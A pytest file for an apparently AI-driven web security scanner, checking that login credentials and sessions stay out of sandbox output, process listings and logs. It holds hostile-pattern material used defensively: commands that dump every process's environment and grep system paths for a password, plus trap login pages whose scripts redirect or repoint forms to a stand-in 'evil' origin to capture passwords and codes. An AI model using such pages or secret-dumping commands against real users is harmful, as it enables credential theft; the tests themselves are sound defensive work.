"""Live check, no LLM: sessions and a browser login in a real sandbox, against localhost.

Needs a Docker daemon that reaches this machine as ``host.docker.internal`` (Docker
Desktop) and the sandbox image, so it only runs when asked for:
``AIRAIDER_DOCKER_TESTS=1 uv run pytest tests/test_authn_docker.py``.
"""

from __future__ import annotations

import argparse
import asyncio
import json
import os
import shlex
import time
import uuid
from typing import TYPE_CHECKING, Any

import pytest
from agents.sandbox.capabilities import Shell
from agents.tool_context import ToolContext

from airaider.agents import factory
from airaider.authn import active_auth, sandbox_auth, set_active_auth
from airaider.authn.manager import IdentityUnavailableError
from airaider.authn.redaction import clear_secrets
from airaider.authn.run import activate_auth
from airaider.config import load_settings
from airaider.core import runner
from airaider.core.untrusted import unwrap
from airaider.report.state import ReportState, set_global_report_state
from tests.auth_app import PASSWORDS, SEED, AuthApp
from tests.slow_login_app import _FIELDS, PageApp, SlowLoginApp


if TYPE_CHECKING:
    from collections.abc import Awaitable, Callable
    from pathlib import Path

    from airaider.authn.sandbox import SandboxAuth


def _answer(text: str) -> dict[str, Any]:
    """The JSON of a tool; its own advice to the agent may follow."""
    data: dict[str, Any] = json.JSONDecoder().raw_decode(text)[0]
    return data


pytestmark = pytest.mark.skipif(
    os.environ.get("AIRAIDER_DOCKER_TESTS") != "1", reason="set AIRAIDER_DOCKER_TESTS=1 to run"
)

PROFILE = """
version: 1
origin: {url}
check: {{url: /me, text: Signed in}}
identities:
  admin:
    role: administrator
    auth: {{method: json, login_url: /api/login, username: root, password: "env:PW_ROOT",
           token_path: data.token}}
  user_a:
    role: customer
    auth: {{method: browser, login_url: /login, username: alice, password: "env:PW_ALICE",
           totp: {{secret: "env:SEED"}}}}
"""
DIR = "/workspace/.ai-raider-auth"
# Every command line and environment that the agent can read in the sandbox.
# The first command is a control: it shows that this listing does see arguments.
PROCESSES = (
    "sh -c 'sleep 2' visible-argument & sleep 0.3; "
    "cat /proc/[0-9]*/cmdline /proc/[0-9]*/environ 2>/dev/null | tr '\\0' '\\n'"
)


async def test_sessions_and_browser_login_in_a_real_sandbox(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    checkout = tmp_path / "checkout"
    checkout.mkdir()
    (checkout / "app.py").write_text("print()\n", encoding="utf-8")
    monkeypatch.chdir(checkout)
    monkeypatch.setattr(factory, "_EXTRA_TOOLS", [])
    monkeypatch.setenv("AIRAIDER_LLM", "openai/gpt-4o")  # never called
    for name in ("alice", "root"):
        monkeypatch.setenv(f"PW_{name.upper()}", PASSWORDS[name])
    monkeypatch.setenv("SEED", SEED)
    password = PASSWORDS["alice"]
    shown: list[str] = []
    raw: dict[str, str] = {}

    with AuthApp() as app:
        app.totp_users.add("alice")
        site = app.url.replace("127.0.0.1", "host.docker.internal")
        profile = tmp_path / "auth.yaml"
        profile.write_text(PROFILE.format(url=app.url), encoding="utf-8")
        target = {
            "type": "web_application",
            "details": {"target_url": site},
            "original": app.url,
        }
        activate_auth(
            argparse.Namespace(
                auth_profile=str(profile), resume=None, instruction="", targets_info=[target]
            )
        )

        async def loop(**kwargs: Any) -> None:
            agent, sandbox = kwargs["agent"], sandbox_auth()
            assert sandbox is not None
            session = sandbox._session
            shell = next(item for item in agent.capabilities if isinstance(item, Shell))
            shell.bind(session)
            tools = {tool.name: tool for tool in [*agent.tools, *shell.tools()]}

            async def call(name: str, **arguments: Any) -> str:
                text = json.dumps(arguments)
                context = ToolContext(
                    context={"agent_id": "root"},
                    tool_name=name,
                    tool_call_id="1",
                    tool_arguments=text,
                )
                shown.append(str(await tools[name].on_invoke_tool(context, text)))
                # The model sees marks around the text of the target; the test reads what is inside.
                return str(unwrap(shown[-1]))

            async def direct(command: str) -> str:
                result = await session.exec(command, timeout=60)
                return bytes(result.stdout).decode("utf-8", "replace")

            async def order(identity: str, number: int) -> str:
                return await call(
                    "exec_command",
                    cmd=f"python3 {DIR}/authn.py request -i {identity} {site}/orders/{number}",
                )

            # The checkout under test contains the runs directory, which must stay invisible.
            raw["checkout"] = await direct("ls -A /workspace/repo")
            raw["runs"] = await direct(
                "cd /workspace/repo/ai-raider_runs && ls -A; touch planted 2>&1; echo $?"
            )
            assert _answer(await call("get_session", identity="admin"))["success"] is True
            assert "order 1001" in await order("admin", 1001)

            login = _answer(
                await call(
                    "browser_login",
                    identity="user_a",
                    username_selector="input[name=email]",
                    password_selector="input[name=pw]",
                    submit_selector="button[name=go]",
                    otp_selector="input[name=code]",
                )
            )
            assert login["success"] is True, login
            raw["processes"] = await direct(PROCESSES)
            raw["files"] = await direct(f"ls -la {DIR}")
            raw["search"] = await direct(
                f"grep -rlF {shlex.quote(password)} {DIR} /tmp /home /root /var/log 2>/dev/null"
            )
            assert "order 1001" in await order("user_a", 1001)
            # The agent looks at what it should not repeat.
            await call("exec_command", cmd=f"cat {DIR}/*.headers {DIR}/*.json; ps auxww; env")

        monkeypatch.setattr(runner, "run_agent_loop", loop)
        config = {"targets": [target], "user_instructions": "", "scan_mode": "quick"}
        name = f"authn-live-{uuid.uuid4().hex[:8]}"
        state = ReportState(name)
        state.set_scan_config(config)
        set_global_report_state(state)
        try:
            await runner.run_airaider_scan(
                scan_config=config,
                scan_id=name,
                image=load_settings().runtime.image,
                local_sources=[{"source_path": str(checkout), "workspace_subdir": "repo"}],
            )
            manager = active_auth()
            assert manager is not None
            assert manager.record()["complete"] is True, manager.record()
        finally:
            set_global_report_state(None)
            set_active_auth(None)
            clear_secrets()
        sessions = list(app.sessions)
        codes = [code for _, code in app.used_codes]

    assert raw["checkout"].split() == ["ai-raider_runs", "app.py"]
    assert "Read-only file system" in raw["runs"]
    assert name not in raw["runs"]
    assert "visible-argument" in raw["processes"]
    assert password not in raw["processes"]
    assert ".fill" not in raw["files"]
    assert ".browser.json" not in raw["files"]
    # Printed for the record: where the password can still be found inside the sandbox.
    print("files in the sandbox that hold the password:", raw["search"].split())  # noqa: T201
    assert sessions
    assert codes
    secrets = [password, PASSWORDS["root"], SEED, *sessions]
    output = "\n".join(shown)
    assert "[REDACTED:" in output
    assert not [secret for secret in secrets if secret in output]
    files = [file for file in (checkout / "ai-raider_runs").rglob("*") if file.is_file()]
    assert {"run.json", "agents.db", "ai-raider.log", "report.html"} & {f.name for f in files}
    for file in files:
        content = file.read_bytes()
        assert not [s for s in secrets if s.encode() in content], file.name


BROWSERS = """
version: 1
origin: {url}
check: {{url: /me, text: Signed in, user: "{{username}}"}}
max_login_attempts: 5
identities:
  admin:
    role: administrator
    auth: {{method: browser, login_url: /login, username: root, password: "env:PW_ROOT"}}
  user_a:
    role: customer
    auth: {{method: browser, login_url: /login, username: alice, password: "env:PW_ALICE"}}
"""
SELECTORS = {
    "username": "input[name=email]",
    "password": "input[name=pw]",
    "submit": "button[name=go]",
}


async def test_browser_logins_do_not_mix_identities_in_a_real_sandbox(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(factory, "_EXTRA_TOOLS", [])
    monkeypatch.setenv("AIRAIDER_LLM", "openai/gpt-4o")  # never called
    for name in ("alice", "root"):
        monkeypatch.setenv(f"PW_{name.upper()}", PASSWORDS[name])
    clean: list[str] = []
    leftovers: list[str] = []
    finished: list[bool] = []

    with AuthApp() as app:
        profile = tmp_path / "auth.yaml"
        profile.write_text(BROWSERS.format(url=app.url), encoding="utf-8")
        site = app.url.replace("127.0.0.1", "host.docker.internal")
        details = {"target_url": site}
        target = {"type": "web_application", "details": details, "original": app.url}
        activate_auth(
            argparse.Namespace(
                auth_profile=str(profile), resume=None, instruction="", targets_info=[target]
            )
        )

        async def loop(**_kwargs: Any) -> None:
            sandbox = sandbox_auth()
            assert sandbox is not None
            manager, browser, check_page = (
                sandbox.manager, sandbox._browser, sandbox._require_login_page
            )  # fmt: skip
            accept, clean_up = manager.accept_browser_state, sandbox._clean_up_browser

            def owners(name: str) -> set[str]:
                session = manager.state(name).session
                cookies = session.cookies if session is not None else []
                return {app.sessions[c["value"]] for c in cookies if c["name"] == "sid"}

            async def note_leftovers() -> None:
                # A closed session stays in the list for a moment, until its process ends.
                await asyncio.sleep(3)
                result = await sandbox._session.exec(
                    f"agent-browser session list; ls {DIR}; {PROCESSES}", timeout=60
                )
                leftovers.append(bytes(result.stdout).decode("utf-8", "replace"))

            async def look_first(name: str) -> None:
                await check_page(name)
                clean.append(await browser("cookies"))

            def lose_the_state(name: str, state: str) -> None:
                if '"sid"' in state:
                    raise TimeoutError
                accept(name, state)

            async def look_last(name: str) -> None:
                clean.append("control " + await browser("cookies"))
                await clean_up(name)

            monkeypatch.setattr(sandbox, "_require_login_page", look_first)
            # alice logs in, then the login breaks off before its session is saved.
            monkeypatch.setattr(manager, "accept_browser_state", lose_the_state)
            monkeypatch.setattr(sandbox, "_clean_up_browser", look_last)
            with pytest.raises(TimeoutError):
                await sandbox.browser_login("user_a", SELECTORS)
            monkeypatch.setattr(manager, "accept_browser_state", accept)
            monkeypatch.setattr(sandbox, "_clean_up_browser", clean_up)
            assert "alice" in app.sessions.values()
            await note_leftovers()

            secrets = manager.state("admin").identity.secrets
            monkeypatch.setitem(secrets, "password", "wrong-password")
            with pytest.raises(IdentityUnavailableError):
                await sandbox.browser_login("admin", SELECTORS)
            assert owners("admin") == set()
            secrets["password"] = PASSWORDS["root"]
            await sandbox.browser_login("admin", SELECTORS)
            assert owners("admin") == {"root"}

            await asyncio.gather(
                sandbox.browser_login("user_a", SELECTORS),
                sandbox.browser_login("admin", SELECTORS),
            )
            assert (owners("user_a"), owners("admin")) == ({"alice"}, {"root"})
            await note_leftovers()
            finished.append(True)

        monkeypatch.setattr(runner, "run_agent_loop", loop)
        config = {"targets": [target], "user_instructions": "", "scan_mode": "quick"}
        name = f"authn-live-{uuid.uuid4().hex[:8]}"
        state = ReportState(name)
        state.set_scan_config(config)
        set_global_report_state(state)
        try:
            await runner.run_airaider_scan(
                scan_config=config, scan_id=name, image=load_settings().runtime.image
            )
        finally:
            set_global_report_state(None)
            set_active_auth(None)
            clear_secrets()

    assert finished == [True]
    # The cookie is visible while alice is logged in, and gone at the start of every login.
    control = [text for text in clean if text.startswith("control ")]
    assert len(control) == 1
    assert "sid" in control[0]
    starts = [text for text in clean if not text.startswith("control ")]
    assert len(starts) >= 5  # more if the page had to be opened again
    assert not [text for text in starts if "sid" in text]
    for text in leftovers:
        assert "visible-argument" in text
        assert "ai-raider-login" not in text
        assert ".fill" not in text
        assert ".browser.json" not in text
        assert not [p for p in PASSWORDS.values() if p in text]


SLOW = """
version: 1
origin: {url}
check: {{url: /me, text: Signed in}}
max_login_attempts: 2
identities:
  user_a:
    role: customer
    auth: {{method: browser, login_url: /slow/{kind}, username: alice,
           password: "env:PW_ALICE", totp: {{secret: "env:SEED"}}}}
"""


async def _in_sandbox(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    app: AuthApp,
    kind: str,
    work: Callable[[SandboxAuth], Awaitable[None]],
    text: str = SLOW,
) -> None:
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(factory, "_EXTRA_TOOLS", [])
    monkeypatch.setenv("AIRAIDER_LLM", "openai/gpt-4o")  # never called
    monkeypatch.setenv("PW_ALICE", PASSWORDS["alice"])
    monkeypatch.setenv("SEED", SEED)
    profile = tmp_path / "auth.yaml"
    profile.write_text(text.format(url=app.url, kind=kind), encoding="utf-8")
    site = app.url.replace("127.0.0.1", "host.docker.internal")
    target = {"type": "web_application", "details": {"target_url": site}, "original": app.url}
    activate_auth(
        argparse.Namespace(
            auth_profile=str(profile), resume=None, instruction="", targets_info=[target]
        )
    )
    finished = []

    async def loop(**_kwargs: Any) -> None:
        sandbox = sandbox_auth()
        assert sandbox is not None
        await work(sandbox)
        finished.append(True)

    monkeypatch.setattr(runner, "run_agent_loop", loop)
    config = {"targets": [target], "user_instructions": "", "scan_mode": "quick"}
    name = f"authn-live-{uuid.uuid4().hex[:8]}"
    state = ReportState(name)
    state.set_scan_config(config)
    set_global_report_state(state)
    try:
        await runner.run_airaider_scan(
            scan_config=config, scan_id=name, image=load_settings().runtime.image
        )
    finally:
        set_global_report_state(None)
        set_active_auth(None)
        clear_secrets()
    assert finished == [True]


@pytest.mark.parametrize(
    ("kind", "late"),
    [("redirect", 100), ("redirect", 1500), ("spa", 1500), ("poll", 1500), ("otp", 1500)],
)
async def test_slow_login_needs_one_attempt_in_a_real_browser(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, kind: str, late: int
) -> None:
    """The answer takes 2 s, and the request leaves ``late`` ms after the click.

    Waiting for an idle network missed a request that had left before the wait began, and
    one that left more than about 900 ms after it.
    """
    with SlowLoginApp(late) as app:

        async def work(sandbox: SandboxAuth) -> None:
            selectors = {**SELECTORS, "otp": "input[name=code]" if kind == "otp" else ""}
            started = time.monotonic()
            await sandbox.browser_login("user_a", selectors)
            print(f"{kind} {late}: {time.monotonic() - started:.1f} s")  # noqa: T201
            state = sandbox.manager.state("user_a")
            assert (state.status, state.failed_attempts) == ("ok", 0)
            assert state.session is not None
            if kind == "spa":
                [stored] = state.session.storage
                assert [item["name"] for item in stored["localStorage"]] == ["token"]

        await _in_sandbox(tmp_path, monkeypatch, app, kind, work)
        assert app.sent == (["password", "code"] if kind == "otp" else ["password"])


@pytest.mark.parametrize("kind", ["redirect", "spa", "poll"])
async def test_wrong_password_is_noticed_in_a_real_browser(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, kind: str
) -> None:
    with SlowLoginApp() as app:

        async def work(sandbox: SandboxAuth) -> None:
            state = sandbox.manager.state("user_a")
            monkeypatch.setitem(state.identity.secrets, "password", "wrong-password")
            started = time.monotonic()
            with pytest.raises(IdentityUnavailableError) as failed:
                await sandbox.browser_login("user_a", SELECTORS)
            taken = time.monotonic() - started
            print(f"{kind}: {taken:.1f} s, {failed.value}")  # noqa: T201
            assert (state.failed_attempts, app.failures["alice"]) == (1, 1)
            if kind != "poll":  # A page that never rests is given the full time.
                assert "still shows its form" in str(failed.value)

        await _in_sandbox(tmp_path, monkeypatch, app, kind, work)


async def test_cancel_while_waiting_closes_the_real_browser(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    with SlowLoginApp() as app:
        app.delay = 15.0

        async def work(sandbox: SandboxAuth) -> None:
            task = asyncio.create_task(sandbox.browser_login("user_a", SELECTORS))
            async with asyncio.timeout(60):
                while not app.sent:
                    await asyncio.sleep(0.1)
            task.cancel()
            with pytest.raises(asyncio.CancelledError):
                await task
            assert sandbox.manager.state("user_a").failed_attempts == 1
            await asyncio.sleep(3)  # until the process of the closed browser has ended
            listing = await sandbox._session.exec(f"agent-browser session list; ls {DIR}")
            text = bytes(listing.stdout).decode()
            assert "ai-raider-login" not in text
            assert ".fill" not in text
            assert ".browser.json" not in text

        await _in_sandbox(tmp_path, monkeypatch, app, "redirect", work)


#: Login pages that would hand the password, or the code, to somebody else.
_FORM = f'<form id="f" method="post" action="{{action}}">{_FIELDS}</form>'
_TRAPS = {
    # Leaves by script while the login waits for the form.
    "sso": "<p>Redirecting</p><script>setTimeout(() => location = '{evil}/login', 1500)</script>",
    # Leaves as soon as the user name is typed.
    "realm": _FORM.format(action="/realm")
    + "<script>f.email.addEventListener('input', () => location = '{evil}/login')</script>",
    "action": _FORM.format(action="{evil}/login"),
    "formaction": _FORM.format(action="/formaction").replace(
        "<button ", '<button formaction="{evil}/login" '
    ),
    # Changes its address when the password is typed.
    "switch": _FORM.format(action="/switch")
    + "<script>f.pw.addEventListener('input', () => f.action = '{evil}/login')</script>",
    # The page with the field for the code leaves while the command for the code runs.
    "code": _FORM.format(action="/code"),
    "POST /code": '<form method="post" action="/code"><input name="code"></form>'
    "<script>setTimeout(() => location = '{evil}/login', 1500)</script>",
    # Hidden or disabled: what is typed would go to the user name.
    "hidden": _FORM.format(action="/hidden").replace('name="pw"', 'name="pw" hidden'),
    "disabled": _FORM.format(action="/disabled").replace('name="pw"', 'name="pw" disabled'),
    "steal": _FORM.format(action="/steal")
    + "<script>f.pw.addEventListener('focus', () => f.email.focus())</script>",
    "twostep": _FORM.format(action="/twostep").replace('name="pw"', 'name="pw" hidden')
    + "<script>f.onsubmit = e => { if (f.pw.hidden) { e.preventDefault(); f.pw.hidden = 0; } }"
    "</script>",
    # This one opens a second after the user name, and works.
    "late": _FORM.format(action="/login").replace('name="pw"', 'name="pw" disabled')
    + "<script>f.insertAdjacentHTML('beforeend', '<input type=hidden name=csrf value=tok>');"
    "f.email.addEventListener('input', () => setTimeout(() => f.pw.disabled = false, 1000))"
    "</script>",
    "comment": _FORM.format(action="/comment")
    + '<form method="post" action="/public"><textarea name="text"></textarea>'
    '<input name="visible"><button name="send">Send</button></form>',
}
_TRAP_PROFILE = """
version: 1
origin: {url}
check: {{url: /me, text: Signed in}}
max_login_attempts: 2
identities:
  dash:
    role: customer
    auth: {{method: browser, login_url: /login, username: alice, password: "env:PW_ALICE"}}
  late:
    role: customer
    auth: {{method: browser, login_url: /late, username: alice, password: "env:PW_ALICE"}}
""" + "".join(
    f"""  {name}:
    role: customer
    auth: {{{{method: browser, login_url: /{name.partition("-")[0]}, username: {name},
           password: "env:PW_TRAP",
           otp_command: {{{{command: [sh, -c, "sleep 4; echo 424242"]}}}}}}}}
"""
    for name in (
        "sso", "realm", "action", "formaction", "switch", "code", "comment", "comment-input",
        "comment-button", "hidden", "disabled", "steal", "twostep",
    )
)  # fmt: skip


async def test_secrets_reach_only_declared_origins_and_the_login_form_in_a_real_browser(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    password = "Passw0rd-trap-7"
    monkeypatch.setenv("PW_TRAP", password)
    monkeypatch.setitem(PASSWORDS, "alice", "--json")  # an option of the browser tool
    public = {**SELECTORS, "submit": "button[name=send]"}
    chosen = {
        "code": {**SELECTORS, "otp": "input[name=code]"},
        "comment": {**public, "password": "textarea[name=text]"},
        "comment-input": {**public, "password": "input[name=visible]"},
        "comment-button": public,
    }
    messages: dict[str, str] = {}
    attempts: dict[str, int] = {}
    lines: list[str] = []
    with PageApp() as app, PageApp() as evil:
        # The other site offers the same fields, so that nothing but its origin protects.
        evil.pages["/login"] = _FORM.format(action="/login") + '<input name="code">'
        there = evil.url.replace("127.0.0.1", "host.docker.internal")
        for path, page in _TRAPS.items():
            key = path if path.startswith("POST ") else f"/{path}"
            app.pages[key] = page.replace("{evil}", there)

        async def work(sandbox: SandboxAuth) -> None:
            run = sandbox._run

            async def note(*command: str, **options: Any) -> str:
                lines.append(" ".join(command))
                return await run(*command, **options)

            monkeypatch.setattr(sandbox, "_run", note)
            xpath = {**SELECTORS, "submit": "//button[@name='go']"}
            await sandbox.browser_login("dash", xpath)
            await sandbox.browser_login("late", SELECTORS)
            for name in sandbox.manager.states:
                if name in ("dash", "late", "anonymous"):
                    continue
                started = time.monotonic()
                with pytest.raises(IdentityUnavailableError) as failed:
                    await sandbox.browser_login(name, chosen.get(name, SELECTORS))
                messages[name] = str(failed.value)
                attempts[name] = sandbox.manager.state(name).failed_attempts
                taken = time.monotonic() - started
                print(f"{name}: {taken:.1f} s, {attempts[name]}, {messages[name]}")  # noqa: T201

        await _in_sandbox(tmp_path, monkeypatch, app, "", work, _TRAP_PROFILE)
        assert evil.posts == []
        # Only the page with the code got its own password.
        assert app.posts == [("/code", {"email": "code", "pw": password})]
        elsewhere = evil.url.replace("127.0.0.1", "localhost")  # a name for this machine
        foreign = ("sso", "realm", "code", "action", "formaction", "switch")
        for name in foreign[:3]:
            assert f"the browser is on {elsewhere}, which is not a declared" in messages[name]
        for name in foreign[3:]:
            assert f"posts to {elsewhere}, which is not a declared" in messages[name]
        assert all("auth_origin" in messages[name] for name in foreign)
    assert "password selector does not lead" in messages["comment"]
    assert "password selector does not lead" in messages["comment-input"]
    assert "not in the form of the password" in messages["comment-button"]
    assert attempts == {name: int(name in ("switch", "code")) for name in messages}
    for name in ("hidden", "disabled", "steal", "twostep"):
        assert "the password was not typed" in messages[name]
    assert len(messages) == 13
    assert lines
    assert not [line for line in lines if password in line or "424242" in line]
